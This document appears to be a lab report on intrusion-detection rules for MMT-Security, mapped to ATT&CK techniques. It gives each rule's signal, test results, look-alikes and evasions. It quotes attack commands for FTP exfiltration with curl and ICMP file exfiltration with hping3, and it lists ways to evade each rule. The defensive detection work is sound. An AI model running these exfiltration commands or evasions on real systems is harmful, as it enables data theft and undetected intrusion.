# MMT rules for issue #91 batch 2, group G2 (writer mmt-G2)

Engine: MMT-Security 1.2.20 (a78a4fd, Dec 5 2026) using MMT-DPI 1.10.3 (6a0afb46), image `attack-us26-b2/mmt:1.2.20` on the DGX (`dgx-spark-remote`, Ubuntu 24.04 arm64), driven through the `~/experiments/attack-us26-b2/bin` shim (`mmt-test-rule` = the skill's `test_rule.sh`, `dpi-lookup` = `dpi_lookup.py` on the image's `mmt_dpi.h`).

Skill: `mmt-rule-generator` v1.17.0 (writers' clone `~/workspace/montimage-projects/srg-attack-us26-b2` at f0f4c4d, read only), run **unattended** once per technique: no push, PR, issue, commit or git state change. Lab traffic: `cyberlab` skill v1.8.0 (`~/experiments/attack-us26-b2/cyberlab` at 123cef8, local checkout; `cyberlab_deps.sh acquire --session mmt-G2`). Every build, capture and test ran on the DGX in `~/experiments/attack-us26-b2/rulegen/mmt-G2/`; nothing ran on the Mac (files were only written and copied there).

Dataset labelling: unknown — no paper or documentation of the benchmark's labelling was given to this writer (fairness rule) → packet signatures, with per-pair thresholds where the attack is a rate or a sequence.

## Result

16 rules, ids 340-343 and 345-356 (344, 357-359 unused), for 12 of the 13 captures; T1133 gets no rule. Every rule: xmllint OK, compiled with -Werror, `test_rule.sh` RESULT PASS (sanity, compile, lint, rule_info, runtime, attack ≥ 1 alert, every benign trace 0 alerts), and RESULT PASS again with `--profiles rule-test` (cyberlab pcapng and checksum-bad copies: same verdicts). In the all-rules matrix no rule fires on any benign trace or on another technique's trace, except rule 355 on the nmap vulnerability scan (7 alerts: NSE scripts produce 404 bursts, a true scan).

By the skill's status rules every rule is **PARTIAL**, not COMPLETE, for environment reasons shared by all: no `check/` registration or `regression.sh` (the shim is not an mmt-security checkout), no `--valgrind` (not supported through the shim), and the cyberlab default benign set (`benign-noise`) was not run (it starts about 12 containers; this writer may run 3). In addition: 342, 343, 346, 347, 348, 349, 350, 351 and 352 read payload bytes because MMT-DPI exposes no usable field (ssh, teamviewer and dhcp are classified only; `dns.queries` was extracted on 0 packets) (WORKAROUND, DPI requests in `lab/mmt/G2/dpi-requests/`); 346-348 rest on crafted traces (timing UNTESTED); 350's rogue server and 349/350's benign clients are scapy emulators.

## Fairness statement

Given: the 13 capture names of group G2 with their one-line metadata (technique, tactic, attack, protocol, tool) from the dataset's Attack_pcaps.csv, the setup notes (`/private/tmp/.../setup/notes.md` on the Mac: engine images and recipe), and the task text.

Looked at: `fetch_intel.py` pages for T1048, T1048.003, T1071, T1071.004, T1133, T1205, T1205.001, T1219, T1557, T1557.003, T1565, T1565.002, T1571, T1595, T1595.002, T1595.003 (with `--capec` against the MITRE CAPEC STIX bundle) and CAPEC-697; tool sources and documentation: mitre/stockpile ability d754878c and docs/Exfiltration-How-Tos.md, antirez/hping datafiller.c and datahandler.c, iputils ping_common.c, BusyBox ping.c, iagox86/dnscat2 doc/protocol.md and server Gemfile, jvinet/knock knockd.conf and knock.c, kamorin/DHCPig (pig.py at legacy-final ca83d8b, current packets.py), iphelix/dnschef dnschef.py, paulc/dnslib dns.py, nmap nselib/http.lua (master and 7.70) and nmap-service-probes, OJ/gobuster libgobuster helpers.go/http.go/version.go, ntop/nDPI teamviewer.c and openvpn.c, the TeamViewer KB page "Ports and URLs used by TeamViewer", a Palo Alto Networks community page on the Windows ping payload, RFC 4253 §4.2, ET Open 7.0.3 rules (TeamViewer entries); the batch-1 pilot bundle `examples/2026-12-02-attack-us26/` (rule 265 design reused for 354, layout); the local Montimage mmt-security `rules/` for existing rules.

Not touched: nothing under `~/datasets/`, `~/experiments/attack-us26-b2/repro` or any `~/experiments/attack-us26*/` path other than this writer's `rulegen/mmt-G2/` and the shared `bin/` and `cyberlab/` tools; no CSE-CIC-IDS2018 data, no flow label, no paper per-technique table; no glob or listing over those trees. Rules were tested only on traffic generated in this run (cyberlab lab captures and crafted traces, labelled per trace).

## Per-technique results

| Capture (technique, attack, tool) | Rule ids | Evidence provenance | Attack alerts | Benign alerts | Gate |
|---|---|---|---|---|---|
| T1048.003 Exfiltration over FTP (TCP, Caldera) | 340 | lab capture: real curl running stockpile d754878c against ProFTPD | 2 (2 uploads) | 0 | PASS |
| T1048.003 Exfiltration over ICMP (hping3) | 341 | lab capture: real hping3 -1 -E file -d 64; benign iputils, BusyBox, Windows-pattern echo (scapy) | 1 (30 requests in one 10 s window) | 0 (benign), 0 (hping3 X-fill) | PASS |
| T1071.004 Command and Control over DNS (dnscat2) | 342, 343 | lab capture: real dnscat2 C client against the dnscat2 Ruby server (server answered NXDOMAIN, so only session-opening queries; idle-poll sizes from the protocol doc) | 342: 2 (tag mode); 343: 1 (domain mode) | 0 | PASS |
| T1133 External Remote Services (OpenVPN, stolen credentials, unauthorized device) | no rule | — | — | — | no network signal (see below) |
| T1205.001 Traffic Signaling (Knockd) | 345 | lab capture: real knockd + iptables + knock client, then OpenSSH | 1 | 0 (benign), 0 (nmap scan) | PASS |
| T1219 Remote Access Software, UDP (TeamViewer) | 347, 348 | crafted (synthetic): nDPI/ET/TeamViewer KB bytes only | 347: 2; 348: 1 | 0 | PASS (crafted) |
| T1219 Remote Access Software, TCP (TeamViewer) | 346, 348 | crafted (synthetic): same | 346: 3 (5938, 443, DynGate branches); 348: 1 | 0 | PASS (crafted) |
| T1557.003 DHCP spoofing (DHCPig, rogue DHCP server) | 349, 350 | lab capture: real DHCPig pig.py against dnsmasq; rogue server and benign clients are scapy emulators | 349: 3 (starvation), 2 (rogue); 350: 1 (rogue) | 0 | PASS |
| T1565.002 Spoofed DNS response over UDP (dnschef) | 351 | lab capture: real dnschef a395411 answering dig; benign dnsmasq TTL 3600 | 3 | 0 (benign); lookalike dnsmasq local-ttl 0: 3 (informational) | PASS |
| T1571 SSH session on port 2200 | 352 | lab capture: real OpenSSH client/server on 2200; benign on 22 | 4 (2 sessions x 2 banners) | 0 | PASS |
| T1595.002 Vulnerability scanning (nmap) | 353, 354 | lab capture: real nmap 7.93 -sS -sV with the vuln NSE category against nginx | 353: 1135; 354: 1 | 0 | PASS |
| T1595.003 Web application scanning, HTTP1 (Dirb) | 355 | lab capture: real dirb 2.22 with small.txt against nginx | 1 | 0 | PASS |
| T1595.003 Web application scanning, HTTP2 (GoBuster) | 355, 356 | lab capture: real gobuster 3.5 with small.txt against nginx | 355: 1; 356: 1 | 0 (benign); 356 on dirb: 0 | PASS |

"Gate" is `test_rule.sh` RESULT PASS plus the profile run; the skill status is PARTIAL for all (see Result).

## No-signal list

- **T1133 External Remote Services — "Access a VPN using stolen credentials from an unauthorized device", OpenVPN: no rule.** With stolen but valid credentials the session is a normal OpenVPN handshake (P_CONTROL_HARD_RESET_CLIENT, then TLS inside the OpenVPN control channel, then encrypted data). What makes it an attack, the credential's theft and the device's lack of authorisation, is not on the wire: the client certificate, user name and password travel inside TLS. An "any OpenVPN" presence rule would flag every legitimate VPN user, and MMT-DPI 1.10.3 has no `openvpn` protocol (`dpi-lookup proto openvpn`: MISSING-PROTO). A per-deployment baseline (a new client address or device for a known VPN server, learn-then-detect) could help where the benign population of VPN clients is known, but the benchmark gives no such baseline and any device change of a real user would also fire.

## How the attack works and how the rule detects it

### Rule 340 — T1048.003 Exfiltration over FTP (Caldera)

**Attack.** Caldera's Advanced Thief adversaries stage files, compress them and run the stockpile ability d754878c "Exfil Compressed Archive to FTP Server". On Linux the agent runs `curl -T ARCHIVE ftp://SERVER/$RemoteName --user USER:PASSWORD`; on Windows FtpWebRequest UploadFile does the same. The remote name is `YYYYMMDDHHMMSS-exfil-PAW-ARCHIVE_NAME`, so each run uploads one archive with a STOR command carrying that name.

**Signal.** FTP control channel, client to server: a TCP payload that starts with `STOR ` and whose argument (same line, first 512 bytes) contains `-exfil-`. Distinctive because the name pattern is hard-coded in the ability; FTP clients and backup jobs do not name uploads `TIMESTAMP-exfil-AGENT_ID-...`.

**Rule logic.** One delay-0 THEN property: event 1 calls `em_caldera_stor(tcp.p_payload, tcp.payload_len)` (bounded scan, stops at CR/LF), event 2 `(ip.src != ip.dst)` adds the addresses. Port independent. One alert per STOR.

**Look-alikes.** Ordinary uploads (lab benign: `STOR notes-2026-12.txt`, `STOR backup-20261205.tar.gz`, a password containing `exfil`) stay silent because only the STOR argument is read. A user who names a file with `-exfil-` would alert.

**Evasions.** Renaming the upload (an operator editing the ability), FTPS or SFTP (encrypted control channel), HTTP or other exfil abilities. The rule detects Caldera's stock ability only; generic FTP-exfiltration volume is not modelled.

**Sources.**
- Attack: https://github.com/mitre/stockpile/blob/master/data/abilities/exfiltration/d754878c-17dd-46dc-891c-a993f8a10336.yml — the ability's linux and windows commands and the remote-name pattern
- Detection: https://attack.mitre.org/techniques/T1048/003/ — DET0149: outbound FTP/HTTP flows after staging and compression

**References.**
- ATT&CK: T1048.003 https://attack.mitre.org/techniques/T1048/003/ — Exfiltration Over Alternative Protocol: Exfiltration Over Unencrypted Non-C2 Protocol
- CAPEC: none found — searched: fetch_intel.py T1048.003 --capec (MITRE CAPEC STIX bundle)
- CVE: none found — searched: the stockpile ability and ATT&CK page (an abuse of FTP, no vulnerability)

### Rule 341 — T1048.003 Exfiltration over ICMP (hping3)

**Attack.** hping3 in ICMP mode with a data file (`hping3 -1 -E FILE -d SIZE`) reads the next SIZE bytes of the file into the data of each echo request (datafiller.c), so the file leaves the network inside pings to a receiver that collects the data.

**Signal.** ICMP echo requests (type 8, code 0) from one host to another whose data (24 bytes or more) matches none of the standard ping fills: after the first 16 bytes not one repeated byte (BusyBox pattern, hping3 'X', zeros), not byte = offset (iputils, BSD), and not the Windows `abcdefghijklmnopqrstuvw` cycle; the 3rd such request of a pair in 10 s alerts. Distinctive because ping tools send fixed fills while file data changes from packet to packet.

**Rule logic.** Delay-0 THEN: event 1 `(icmp.type == 8)` and `em_icmp_exfil(icmp.p_data, ip.tot_len, ip.header_len, ip.src, ip.dst, meta.utime)` (icmp.p_data points at the ICMP header; data = +8, length from the IP header), counter per pair in a 10 s tumbling window, one alert per window. Event 2 addresses.

**Look-alikes.** iputils ping (default and -s 120), BusyBox ping and Windows-pattern echoes in the lab benign trace: 0 alerts; hping3 without a file ('X' fill): 0 alerts (not exfiltration). Monitoring tools that put changing data (for example timestamps over the whole payload) in pings would alert after 3 in 10 s.

**Evasions.** Data shorter than 24 bytes per packet, fewer than 3 packets per 10 s, data in echo replies only, data encoded to look like a fill, or other ICMP types. ICMP tunnels that also use replies (ptunnel, icmpsh) are covered only through their requests.

**Sources.**
- Attack: https://github.com/antirez/hping/blob/master/datafiller.c — -E file copied into each packet, padding with zeros at EOF
- Detection: https://attack.mitre.org/techniques/T1048/003/ — DET0149: abnormal outbound flows over unencrypted protocols; fills from https://github.com/iputils/iputils/blob/master/ping/ping_common.c, https://github.com/mirror/busybox/blob/master/networking/ping.c and https://live.paloaltonetworks.com/t5/general-topics/icmp-covert-channel-allow-only-icmp-ping-packet-that-has/td-p/259933 (Windows payload)

**References.**
- ATT&CK: T1048.003 https://attack.mitre.org/techniques/T1048/003/ — Exfiltration Over Alternative Protocol: Exfiltration Over Unencrypted Non-C2 Protocol
- CAPEC: none found — searched: fetch_intel.py T1048.003 --capec
- CVE: none found — searched: hping3 sources and the ATT&CK page (no vulnerability)

### Rules 342 and 343 — T1071.004 Command and Control over DNS (dnscat2)

**Attack.** dnscat2 runs its own reliable session protocol inside DNS: the client hex-encodes each message into the query name and the server answers in TXT, CNAME, MX, A or AAAA records. With no domain the client sends `dnscat.HEX` straight to the server (tag mode); with an attacker domain it sends `HEX.HEX.DOMAIN` through the resolver hierarchy (domain mode). The client polls about once per second.

**Signal.** DNS over UDP to port 53, queries (QR=0). Rule 342: the name starts with the label `dnscat` followed by a hex label (the protocol's tag). Rule 343: labels before the last two (the base domain) are hex digits only, 18 or more in total with one label of 16 or more, and one client sends 10 such queries for one base domain within 60 s. Distinctive because host names are words, not long hex strings, and a resolver re-uses a cached name instead of asking a new hex name every second.

**Rule logic.** Both delay-0 THEN properties parse the question name from `udp.p_payload` (`dns.queries` was not extracted by this DPI build, probe count 0). 342: one alert per client and server per 10 s. 343: FNV hash of the base domain plus the client address keys a 60 s tumbling counter, one alert per window. Event 2 addresses.

**Look-alikes.** Lab benign: in-addr.arpa and ip6.arpa PTR (one-character labels), an `_msdcs` GUID name (dashes), CDN names, one 32-character hex label queried once: 0 alerts. Anti-virus reputation services that query hashes as hex labels (for example file-hash lookups) at more than 10 per minute to one domain would alert on 343.

**Evasions.** Base32/base64 tunnels (iodine, DNSExfiltrator), a tunnel slowed below 10 queries per minute, queries over TCP or DoH/DoT, and a modified dnscat2 tag. Tag-mode traffic does not trigger 343 (the `dnscat` label is not hex), which is why 342 exists. The lab traces hold only session-opening queries (about 130 hex digits) because the server answered NXDOMAIN; an established session polls with 17-byte encrypted packets (34 hex digits) or 9-byte unencrypted ones (18 hex digits, doc/protocol.md: 5-byte header, 6-byte signature, 2-byte nonce, SEQ and ACK), which is why the minimum is 18; those idle polls themselves were not captured.

**Sources.**
- Attack: https://github.com/iagox86/dnscat2/blob/master/doc/protocol.md — hex encoding, tag prefix `dnscat.` or domain postfix, record types, polling
- Detection: https://attack.mitre.org/techniques/T1071/004/ — DET0400: anomalous DNS query content, long or high-entropy names and high query volume

**References.**
- ATT&CK: T1071.004 https://attack.mitre.org/techniques/T1071/004/ — Application Layer Protocol: DNS
- CAPEC: none found — searched: fetch_intel.py T1071.004 --capec
- CVE: none found — searched: dnscat2 documentation and the ATT&CK page (no vulnerability)

### Rule 345 — T1205.001 Traffic Signaling: port knocking (knockd)

**Attack.** knockd sniffs the interface and, when one source sends connection attempts to a secret sequence of closed ports within seq_timeout (example config: 7000, 8000, 9000 in 5 s), runs a command that opens a hidden port (an iptables ACCEPT for that source on SSH). The client (`knock`) opens one non-blocking connect per port and closes it at once, then connects to the opened port.

**Signal.** TCP between one client and one server: SYN-only segments to 3 to 10 distinct ports that never got a SYN-ACK, followed within 30 s of the first of them by a SYN-ACK from the server to that client on another port. Distinctive because a normal client connects to a port it knows is open; a failed connect retries the same port, so several distinct dead ports right before a first successful handshake is the knock. More than 10 dead ports is a scan.

**Rule logic.** Delay-0 THEN: event 1 `((tcp.flags == 2) || (tcp.flags == 18))` and `em_knock(...)`: SYNs add the destination port to a per-pair list (16 slots, 30 s); a SYN-ACK removes its own port, then counts the live dead ports; 3 to 10 and not overflowed alerts, once per pair per 30 s. Event 2 addresses.

**Look-alikes.** Lab benign (HTTP on 8080 plus an ssh attempt to the filtered port 22 with SYN retransmissions): 0 alerts; the nmap scan of 1024 ports (matrix): 0 alerts. A client that tries three dead ports of a server before finding the right one (misconfigured application failover) would alert.

**Evasions.** UDP knocks (`knock -u`), knocks spread over more than 30 s, knock sequences that include the port later opened, a single-port knock, single-packet authorization (fwknop), and knocks from one host with the connection from another.

**Sources.**
- Attack: https://github.com/jvinet/knock/blob/master/knockd.conf — openSSH sequence 7000,8000,9000, seq_timeout 5, tcpflags syn; https://github.com/jvinet/knock/blob/master/src/knock.c — one non-blocking connect per port
- Detection: https://attack.mitre.org/techniques/T1205/001/ — DET0302: a source touches a short sequence of closed ports, then completes the first successful handshake

**References.**
- ATT&CK: T1205.001 https://attack.mitre.org/techniques/T1205/001/ — Traffic Signaling: Port Knocking
- CAPEC: none found — searched: fetch_intel.py T1205.001 --capec
- CVE: none found — searched: knockd sources and the ATT&CK page (no vulnerability)

### Rules 346, 347 and 348 — T1219 Remote Access Software: TeamViewer (TCP and UDP)

**Attack.** The adversary installs or uses TeamViewer as an alternate command-and-control channel. The client resolves TeamViewer's master and router servers (master*.teamviewer.com, router*.teamviewer.com), connects out on TCP/UDP 5938 (falling back to TCP 443, then HTTP on 80) and may switch to direct UDP with the peer; the remote-control session runs inside that channel.

**Signal.** Rule 346 (TCP): a segment starting with the TeamViewer message bytes 0x17 0x24 on port 5938, or 4 TeamViewer messages (0x17 0x24, then 0x11 0x30) per pair within 60 s on another port, or the HTTP User-Agent `Mozilla/4.0 (compatible; MSIE 6.0; DynGate)`. Rule 347 (UDP): a datagram with 0x17 0x24 at payload offset 11 on port 5938, or 4 such datagrams in a row per pair. Rule 348 (DNS): a query for a `.teamviewer.com` name that does not start with `www`. Distinctive because 0x17 0x24 starts no common protocol (TLS application data is 0x17 0x03), 5938 is TeamViewer's primary port, DynGate is TeamViewer's client name, and only the client resolves the master/router names.

**Rule logic.** Three delay-0 THEN properties reading `tcp.p_payload` / `udp.p_payload` (MMT-DPI classifies `teamviewer` but exposes no fields). 346: per-pair (direction-independent) state, a 0x11 0x30 counts only after a 0x17 0x24, one alert per pair per 60 s. 347: per-pair run counter reset by any unmarked datagram, one alert per pair per 60 s. 348: DNS name parsed from the payload, one alert per client per 180 s (as ET Open 2060630). Event 2 addresses. The crafted tv-tcp trace exercises each branch once: 5938, a 443 session to a second server (4 messages), and the DynGate request (3 alerts).

**Look-alikes.** Crafted benign trace (TLS on 443, HTTP on 80, DNS for www.teamviewer.com, 300 RTP-like UDP datagrams with random payloads): 0 alerts. Users browsing other teamviewer.com host names (login, download pages) alert on 348. Legitimate TeamViewer use by IT staff alerts on all three (the rules detect the tool, not its intent).

**Evasions.** TeamViewer over TCP 443 with fewer than 4 messages per minute, a custom User-Agent on the HTTP fallback, DNS over HTTPS or a hosts-file entry (348), other remote access tools (AnyDesk, RustDesk), and any change of TeamViewer's framing bytes in a later version.

**Sources.**
- Attack: https://www.teamviewer.com/en/global/support/knowledge-base/teamviewer-remote/troubleshooting/ports-used-by-teamviewer/ — TCP/UDP 5938, TCP 443 and 80 fallback, master*/router*.teamviewer.com
- Detection: https://github.com/ntop/nDPI/blob/dev/src/lib/protocols/teamviewer.c — TCP 0x17 0x24 / 0x11 0x30 and UDP offset-11 markers; ET Open https://rules.emergingthreats.net/open/suricata-7.0.3/emerging.rules.tar.gz sids 2008794/2008795 (keep-alive 17 24 1B 00 00), 2009475 (DynGate User-Agent), 2060630 (teamviewer.com DNS lookup)
- Also: https://attack.mitre.org/techniques/T1219/ — DET0496 (host side): long-lived outbound connection of a remote-access agent

**References.**
- ATT&CK: T1219 https://attack.mitre.org/techniques/T1219/ — Remote Access Tools
- CAPEC: none found — searched: fetch_intel.py T1219 --capec
- CVE: none found — searched: ATT&CK T1219 and the ET Open TeamViewer rules (tool use, no vulnerability)

### Rules 349 and 350 — T1557.003 Adversary-in-the-Middle: DHCP spoofing (DHCPig and a rogue DHCP server)

**Attack.** DHCPig sends DHCP DISCOVERs, each with a new random client hardware address, and completes the leases until the legitimate server's pool is empty. A rogue DHCP server on the segment ("servidor DHCP") then answers new clients with a lease whose router and DNS server are the attacker, putting it in the middle of their traffic.

**Signal.** DHCPv4 over UDP. Rule 349: DISCOVERs (BOOTP op 1, option 53 = 1) to port 67 carrying 20 distinct client hardware addresses within 10 s. Rule 350: OFFER or ACK (op 2, option 53 = 2 or 5) from port 67 whose server identifier (option 54, else the IPv4 source) differs from another server identifier that sent an OFFER or ACK in the previous 300 s. Distinctive because each real client discovers once per boot or lease loss with its own MAC, and a segment normally has one DHCP server.

**Rule logic.** Two delay-0 THEN properties parsing BOOTP from `udp.p_payload` (MMT-DPI dhcp has no fields). 349: one global 10 s tumbling window with up to 20 stored MACs, one alert per window. 350: table of up to 8 server identifiers with last-seen time, one alert per identifier per 300 s. Event 2 adds ports or addresses.

**Look-alikes.** Lab benign (three DORA exchanges with one server): 0 alerts; the starvation trace alone does not trigger 350 (one server). A mass boot of 20 machines in 10 s (349) and redundant DHCP servers or failover pairs (350) would alert.

**Evasions.** A slow starvation (fewer than 20 new MACs per 10 s), DHCPv6, starvation through a relay (giaddr) where one segment is split across captures, and a rogue server alone on a segment whose legitimate server stays silent for 300 s.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1557/003/ — rogue DHCP server handing out adversary-owned gateway and DNS, DHCP exhaustion; https://github.com/kamorin/DHCPig — pig.py DISCOVER with random chaddr until the pool is exhausted
- Detection: https://attack.mitre.org/techniques/T1557/003/ — DET0468: rogue DHCP server activity, DHCP exhaustion, multiple competing DHCP OFFERs seen by packet capture or IDS (AN1291); CAPEC-697 https://capec.mitre.org/data/definitions/697.html

**References.**
- ATT&CK: T1557.003 https://attack.mitre.org/techniques/T1557/003/ — Adversary-in-the-Middle: DHCP Spoofing
- CAPEC: CAPEC-697 https://capec.mitre.org/data/definitions/697.html — DHCP Spoofing
- CVE: none found — searched: ATT&CK T1557.003, CAPEC-697, DHCPig README (protocol abuse, no vulnerability)

### Rule 351 — T1565.002 Transmitted Data Manipulation: spoofed DNS response (dnschef)

**Attack.** dnschef is a DNS proxy the adversary puts in the victim's resolution path (as its configured resolver or behind a redirection). For chosen names it answers with "cooked" records pointing to an attacker IP and proxies the rest, so the victim is sent to the malicious host.

**Signal.** DNS over UDP from port 53: a response with QR=1, opcode 0, rcode 0, AA=1, one question, at least one answer, no authority and no additional record, whose first answer has TTL 0. Distinctive because dnschef builds each cooked reply with `DNSHeader(qr=1, aa=1, ra=1)` and `RR(qname, type, rdata)` without a ttl, so dnslib's default TTL 0 goes on the wire and the client's EDNS OPT is not echoed; recursive resolvers answer with AA=0 and authoritative zones use non-zero TTLs.

**Rule logic.** Delay-0 THEN: event 1 `(udp.src_port == 53)` and `em_dnschef_reply(udp.p_payload, udp.len, ...)` (header checks, skips the question and the first answer name, reads the TTL), one alert per server and client per second. Event 2 addresses.

**Look-alikes.** dnsmasq as an authoritative server with TTL 3600 (lab benign): 0 alerts. dnsmasq with its default `local-ttl` 0 answering its own host records (lab lookalike trace): 3 alerts, on the queries sent without EDNS (dnsmasq echoes the OPT record otherwise, so ARCOUNT is 1). Small home routers running dnsmasq for local names are therefore a known false-positive source.

**Evasions.** dnschef patched to set a TTL, other spoofing tools (ettercap dns_spoof, bettercap) with their own TTLs, spoofed answers that are not authoritative, DNS over TCP. Proxied (non-cooked) answers are never flagged.

**Sources.**
- Attack: https://github.com/iphelix/dnschef/blob/master/dnschef.py — cooked replies DNSHeader(qr=1, aa=1, ra=1), RR without ttl
- Detection: https://attack.mitre.org/techniques/T1565/002/ — DET0254: anomalies in transmitted data, man-in-the-middle modification; https://github.com/paulc/dnslib/blob/master/dnslib/dns.py — RR(..., ttl=0) default

**References.**
- ATT&CK: T1565.002 https://attack.mitre.org/techniques/T1565/002/ — Data Manipulation: Transmitted Data Manipulation
- CAPEC: none found — searched: fetch_intel.py T1565.002 --capec (its only mapped pattern is the Bluetooth KNOB attack, unrelated)
- CVE: none found — searched: dnschef README/source and the ATT&CK page (no vulnerability)

### Rule 352 — T1571 Non-Standard Port: SSH on port 2200

**Attack.** The adversary runs SSH on a port not associated with it (TCP 2200 instead of 22) so that port-based filtering and protocol-by-port analysis miss the remote shell.

**Signal.** TCP, either direction: a payload that starts with the SSH identification string `SSH-2.0-` or `SSH-1.99-` (RFC 4253 section 4.2) while neither TCP port is 22. Distinctive because every SSH connection opens with that cleartext banner from both sides; on another port it is SSH where the port does not announce it.

**Rule logic.** Delay-0 THEN: event 1 checks both ports against 22 and `em_ssh_banner(tcp.p_payload, tcp.payload_len)`; event 2 addresses. Two alerts per session (server and client banner).

**Look-alikes.** The same session on port 22 (lab benign): 0 alerts. Every SSH service on an alternative port (2222 for Git hosting or containers, 830 NETCONF over SSH) alerts: the rule reports the protocol/port mismatch, not intent.

**Evasions.** Wrapping SSH in TLS (stunnel) or HTTP, port 22 itself, other protocols on non-standard ports (only SSH is checked).

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1571/ — protocol and port pairings not typically associated; https://www.rfc-editor.org/rfc/rfc4253#section-4.2 — the SSH banner
- Detection: https://attack.mitre.org/techniques/T1571/ — DET0227: protocols inconsistent with the assigned port

**References.**
- ATT&CK: T1571 https://attack.mitre.org/techniques/T1571/ — Non-Standard Port
- CAPEC: none found — searched: fetch_intel.py T1571 --capec
- CVE: none found — searched: ATT&CK T1571 (no vulnerability)

### Rules 353 and 354 — T1595.002 Vulnerability scanning (nmap)

**Attack.** nmap scans the target's ports, identifies the software on the open ones (-sV) and runs NSE checks for known flaws (for example the `vuln` category). Version detection sends fixed probe strings from nmap-service-probes, and every NSE HTTP script goes through nselib/http.lua.

**Signal.** Rule 353: a TCP payload (first 2048 bytes) holding one of nmap's compiled-in strings: the NSE User-Agent `Nmap Scripting Engine`, the NSE 404 probes `/nmaplowercheck`, `/NmapUpperCheck`, `/Nmap/folder/check`, the -sV FourOhFourRequest path `/nice%20ports%2C/Tri%6Eity.txt%2ebak` or the SIPOptions URI `sip:nm@nm`. Rule 354: probe segments (SYN-only, FIN-only, FIN+PSH+URG) to 20 distinct ports of one host from one source within 5 s. Distinctive because those strings exist only in nmap (checked in master and tag 7.70 of http.lua) and normal clients do not fan out over 20 ports in seconds.

**Rule logic.** 353: delay-0 THEN, bounded multi-string scan of `tcp.p_payload`, one alert per (source, destination, source port) per second. 354: the batch-1 pilot design (rule 265), per-pair 5 s tumbling window over distinct destination ports, one alert per pair and window.

**Look-alikes.** Lab benign (browser-like curl requests): 0 alerts for both. Authorised vulnerability scanners in the benign traffic would alert (true positives of a scan). 354 also fires on any port scan, not only vulnerability scans.

**Evasions.** A changed NSE User-Agent (`--script-args http.useragent=...`), scans without NSE HTTP scripts on services matched before FourOhFourRequest (the lab nginx was identified by GetRequest, so the nice-ports probe was not sent), other scanners (OpenVAS, Nessus) for 353, and slow scans (-T0/-T1) for 354.

**Sources.**
- Attack: https://github.com/nmap/nmap/blob/master/nselib/http.lua — USER_AGENT default and identify_404 URLs; https://github.com/nmap/nmap/blob/master/nmap-service-probes — FourOhFourRequest and SIPOptions probes; https://nmap.org/book/man-port-scanning-techniques.html — probe types
- Detection: https://attack.mitre.org/techniques/T1595/002/ — DET0867: anomalous syntax and gratuitous traffic patterns of scanning

**References.**
- ATT&CK: T1595.002 https://attack.mitre.org/techniques/T1595/002/ — Active Scanning: Vulnerability Scanning
- CAPEC: none found — searched: fetch_intel.py T1595.002 --capec (only the generic Footprinting pattern via the parent T1595, not kept)
- CVE: none found — searched: nmap documentation and the ATT&CK page (scanning exploits no vulnerability)

### Rules 355 and 356 — T1595.003 Web application scanning (dirb, gobuster)

**Attack.** Wordlist scanners request one path per word of a list against a web server and keep the paths that do not answer 404 (dirb, GoBuster, DirBuster are the examples ATT&CK names). On a LAN they send hundreds of requests per second.

**Signal.** Rule 355: HTTP responses with status 404 (payload starts `HTTP/1.x 404`) from one server to one client, 30 within 10 s. Rule 356: an HTTP request whose headers hold `User-Agent: gobuster/` (gobuster's default, `gobuster/VERSION`). Distinctive because a browser asks for paths it was given, so only a few of its requests miss, while a wordlist scan misses on almost every request; the User-Agent is gobuster's own.

**Rule logic.** 355: delay-0 THEN on `tcp.p_payload`, per (server, client) 10 s tumbling counter of 404 responses, one alert per pair and window. 356: case-insensitive header scan in the first 2048 bytes, one alert per pair per 10 s.

**Look-alikes.** Lab benign (17 browser requests, 6 of them 404): 0 alerts. A page referencing many missing assets in one load (30+ broken images) would trigger 355; dirb's IE6 User-Agent is shared with old clients, so dirb has no User-Agent rule.

**Evasions.** Throttled scans (dirb -z, gobuster delay option) below 3 per second, scans against servers that answer 200 or 302 for unknown paths (wildcard responses; gobuster detects them and stops), HTTPS, a custom or random User-Agent for 356.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1595/003/ — wordlist scanning with Dirb, DirBuster and GoBuster; https://github.com/OJ/gobuster/blob/master/libgobuster/helpers.go — DefaultUserAgent `gobuster/` + VERSION
- Detection: https://attack.mitre.org/techniques/T1595/003/ — DET0868 Detection of Wordlist Scanning: large quantities of requests from a single source

**References.**
- ATT&CK: T1595.003 https://attack.mitre.org/techniques/T1595/003/ — Active Scanning: Wordlist Scanning
- CAPEC: none found — searched: fetch_intel.py T1595.003 --capec (only the generic Footprinting pattern via the parent T1595, not kept)
- CVE: none found — searched: ATT&CK T1595.003, gobuster and dirb documentation (no vulnerability)

## Exact test commands

On the DGX, from `~/experiments/attack-us26-b2/rulegen/mmt-G2` (copy of `lab/mmt/G2/run_tests.sh`, output in `lab/mmt/G2/test-results.txt`):

```bash
. ~/experiments/attack-us26-b2/bin/env.sh
CL=$CYBERLAB_DIR/skills/cyberlab/scripts; cd ~/experiments/attack-us26-b2/rulegen/mmt-G2/labs
$CL/cyberlab check <lab>; CYBERLAB_TIMEOUT=600 $CL/cyberlab run <lab> <mode>      # every lab trace: RESULT PASS, 0 packets dropped, teardown PASS
$CL/cyberlab craft mmt-g2-346-teamviewer <tv-tcp|tv-udp|benign>.pcap --script gen_tv.py -- <tv-tcp|tv-udp|benign>
cd .. && bash run_tests.sh > test-results.txt     # inside:
#   docker run --rm --network none -v $W/rules:/x:ro attack-us26-b2/mmt:1.2.20 sh -c 'xmllint --noout /x/*.xml'
#   mmt-test-rule --rule rules/<id>.<name>.xml --id <id> --attack labs/<lab>/out/<a>.pcap --benign labs/<lab>/out/<b>.pcap      (main run)
#   mmt-test-rule ... --profiles rule-test --cyberlab $CL                                                            (pcapng and checksum-bad copies)
#   $MMT_SEC_REPO/compile_rule matrix/rules/<id>.so rules/<id>.<name>.xml -Werror; cd matrix && mmt_sec_standalone -t <pcap> -f out/<name>/
$SRG/skills/mmt-rule-generator/scripts/probe_attrs.sh <pcap> <attributes>      # DPI extraction (below)
python3 $SRG/skills/mmt-rule-generator/scripts/check_attack_signal.py --report rulegen/mmt-G2.md --rule mmt-rules/<each of the 16 files>
```

The per-rule pcaps, ids and names are in `run_tests.sh` (`run_all`). Final run: 16 of 16 XMLLINT OK, 32 of 32 RESULT PASS (16 main + 16 profile runs), no FAIL line. `check_attack_signal.py --report rulegen/mmt-G2.md` with all 16 rule files: RESULT PASS (`lab/mmt/G2/check_attack_signal.txt`).

